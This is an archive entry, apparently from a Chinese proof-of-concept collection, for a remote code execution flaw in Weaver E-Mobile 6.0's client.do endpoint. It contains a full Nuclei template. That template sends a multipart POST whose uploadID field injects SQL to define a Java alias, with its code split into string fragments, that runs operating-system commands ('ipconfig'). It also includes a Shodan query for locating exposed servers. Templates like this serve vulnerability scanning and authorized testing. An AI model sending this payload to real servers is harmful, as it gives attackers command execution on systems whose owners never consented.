---
title: 'weaver-e-mobile-rce: Weaver E-mobile client.do - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: E-mobile client.do
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-e-mobile-rce.yaml
biupoc_url: https://poc.biu.life/ti/xuxUWvWnHrnBdMn0ogCowMvnC7Z7QQ-OwGKfQAfy_qnct01bQWlP4MxDR1EP7m1kCcw4FQ6Zj_2LHHSpbctpX1UDGtLscwDQRTUnuqYtBwvVEiJExw
references:
- https://s4e.io/tools/weaver-e-mobile-remote-code-execution
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEE-Mobile-client.do%E5%AD%98%E5%9C%A8%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3291085.html
- https://www.cnblogs.com/pursue-security/p/17672543.html
- https://github.com/izj007/wechat/blob/main/articles/%5B%E5%BC%A5%E5%A4%A9%E5%AE%89%E5%85%A8%E5%AE%9E%E9%AA%8C%E5%AE%A4%5D-2023-8-5-%E6%B3%9B%E5%BE%AEE-Mobile%206.0%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.gm7.org/archives/35695
- https://security.zone.ci/secarticles/wx/490802.html
- https://cn-sec.com/archives/2640508.html
- https://github.com/emadshanab/goby-poc6/blob/master/Weaver-EMobile-login.do-Struts2-RCE.json
- https://www.hzon.com/securityStudies/safety/90269021600686082.html
---

# weaver-e-mobile-rce: Weaver E-mobile client.do - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/xuxUWvWnHrnBdMn0ogCowMvnC7Z7QQ-OwGKfQAfy_qnct01bQWlP4MxDR1EP7m1kCcw4FQ6Zj_2LHHSpbctpX1UDGtLscwDQRTUnuqYtBwvVEiJExw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：E-mobile client.do
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

E-Mobile 6.0 has a command execution vulnerability. It has now been confirmed that this vulnerability can be exploited by an attacker. In some cases, user input may be passed directly to the command execution function of the underlying operating system. An attacker can insert special characters or Command sequence to trick the application into executing it as a valid command, thus gaining command execution permissions from the server.

## PoC

```yaml
id: weaver-e-mobile-rce

info:
  name: Weaver E-mobile client.do - Remote Code Execution
  author: SleepingBag945
  severity: critical
  description: |
    E-Mobile 6.0 has a command execution vulnerability. It has now been confirmed that this vulnerability can be exploited by an attacker. In some cases, user input may be passed directly to the command execution function of the underlying operating system. An attacker can insert special characters or Command sequence to trick the application into executing it as a valid command, thus gaining command execution permissions from the server.
  reference:
    - https://mp.weixin.qq.com/s/z-WN2_MTxdk3z4LvchXkXw
    - https://github.com/MrWQ/vulnerability-paper/blob/master/bugs/%E6%B3%9B%E5%BE%AE%20E-Mobile%206.0%20%E5%AD%98%E5%9C%A8%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.html:"E-Mobile&nbsp"
  tags: e-mobile,rce,weaver,intrusive,vuln

http:
  - raw:
      - |
        POST /client.do HTTP/1.1
        Host: {{Hostname}}
        User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:91.0) Gecko/20100101 Firefox/91.0
        Accept: */*
        Accept-Language: en-US,en;q=0.5
        Accept-Encoding: gzip, deflate
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{randstr}}

        ------WebKitFormBoundary{{randstr}}
        Content-Disposition: form-data; name="method"

        getupload
        ------WebKitFormBoundary{{randstr}}
        Content-Disposition: form-data; name="uploadID"

        1';CREATE ALIAS if not exists MzSNqKsZTagmf AS CONCAT('void e(String cmd) throws java.la','ng.Exception{','Object curren','tRequest = Thre','ad.currentT','hread().getConte','xtClass','Loader().loadC','lass("com.caucho.server.dispatch.ServletInvocation").getMet','hod("getContextRequest").inv','oke(null);java.la','ng.reflect.Field _responseF = currentRequest.getCl','ass().getSuperc','lass().getDeclar','edField("_response");_responseF.setAcce','ssible(true);Object response = _responseF.get(currentRequest);java.la','ng.reflect.Method getWriterM = response.getCl','ass().getMethod("getWriter");java.i','o.Writer writer = (java.i','o.Writer)getWriterM.inv','oke(response);java.ut','il.Scan','ner scan','ner = (new java.util.Scann','er(Runt','ime.getRunt','ime().ex','ec(cmd).getInput','Stream())).useDelimiter("\\A");writer.write(scan','ner.hasNext()?sca','nner.next():"");}');CALL MzSNqKsZTagmf('ipconfig');--
        ------WebKitFormBoundary{{randstr}}--

    matchers-condition: and
    matchers:
      - type: dsl
        dsl:
          - status_code == 200
          - contains(body,'Windows IP Configuration')
        condition: and

      - type: word
        part: header
        words:
          - "application/json"
          - "text/html"
        negative: true
        condition: and
# digest: 4b0a00483046022100abb21fb96066225fffe78180d808503ff07ad62135565347c64f2fd1092e4d33022100afbbcf2f957ff92b9899de01055225ea2147af1e5a933f9e01c8bc0b1eea1166:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_weaver-e-mobile-rce-weaver-e-mobile-client-do-remote-code-execution.yaml`](../../pocs/2025/2025_weaver-e-mobile-rce-weaver-e-mobile-client-do-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-e-mobile-rce.yaml
- https://s4e.io/tools/weaver-e-mobile-remote-code-execution
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEE-Mobile-client.do%E5%AD%98%E5%9C%A8%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3291085.html
- https://www.cnblogs.com/pursue-security/p/17672543.html
- https://github.com/izj007/wechat/blob/main/articles/%5B%E5%BC%A5%E5%A4%A9%E5%AE%89%E5%85%A8%E5%AE%9E%E9%AA%8C%E5%AE%A4%5D-2023-8-5-%E6%B3%9B%E5%BE%AEE-Mobile%206.0%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.gm7.org/archives/35695
- https://security.zone.ci/secarticles/wx/490802.html
- https://cn-sec.com/archives/2640508.html
- https://github.com/emadshanab/goby-poc6/blob/master/Weaver-EMobile-login.do-Struts2-RCE.json
- https://www.hzon.com/securityStudies/safety/90269021600686082.html
